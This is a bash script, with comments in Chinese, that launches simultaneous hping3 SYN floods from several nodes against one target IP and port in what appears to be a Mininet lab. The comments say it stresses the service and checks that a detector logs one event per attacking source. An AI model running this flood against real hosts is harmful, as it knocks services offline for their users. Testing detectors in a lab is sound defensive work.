#!/usr/bin/env bash
# multi_flood.sh - 多來源並行 SYN flood（分散式攻擊，效果比單一來源明顯；也驗證多來源同時偵測）。
#   同時從多個攻擊節點對同一目標發 flood，總流量疊加 → 對服務的衝擊更大，
#   偵測端 (s1_guard_watch) 應同時對每個來源各產生一筆事件。
# usage: ./multi_flood.sh [target_ip] [port] [duration_s] [node1 node2 ...]
#        ./multi_flood.sh 192.168.20.100 8080 8 h1 h2 Border
set -uo pipefail
TARGET="${1:-192.168.20.100}"; PORT="${2:-8080}"; DUR="${3:-8}"
shift 3 2>/dev/null || true
NODES=("$@"); [ ${#NODES[@]} -eq 0 ] && NODES=(h1 h2 Border)

echo "========== 多來源並行 flood → ${TARGET}:${PORT} (${DUR}s) =========="
echo "攻擊來源: ${NODES[*]}"
pids=()
for N in "${NODES[@]}"; do
  echo "  [start] ${N} -> ${TARGET}:${PORT}"
  # --flood 全速發送；--rand-source 關閉（要讓每個節點以「自己的 IP」被偵測到）
  mx "$N" timeout "${DUR}s" hping3 -S -p "$PORT" --flood "$TARGET" >/dev/null 2>&1 &
  pids+=($!)
done
echo "  ...${#NODES[@]} 個來源同時攻擊中，等待 ${DUR}s"
for p in "${pids[@]}"; do wait "$p" 2>/dev/null || true; done
echo "========== 並行 flood 結束 (預期: 每個來源各一筆偵測事件) =========="
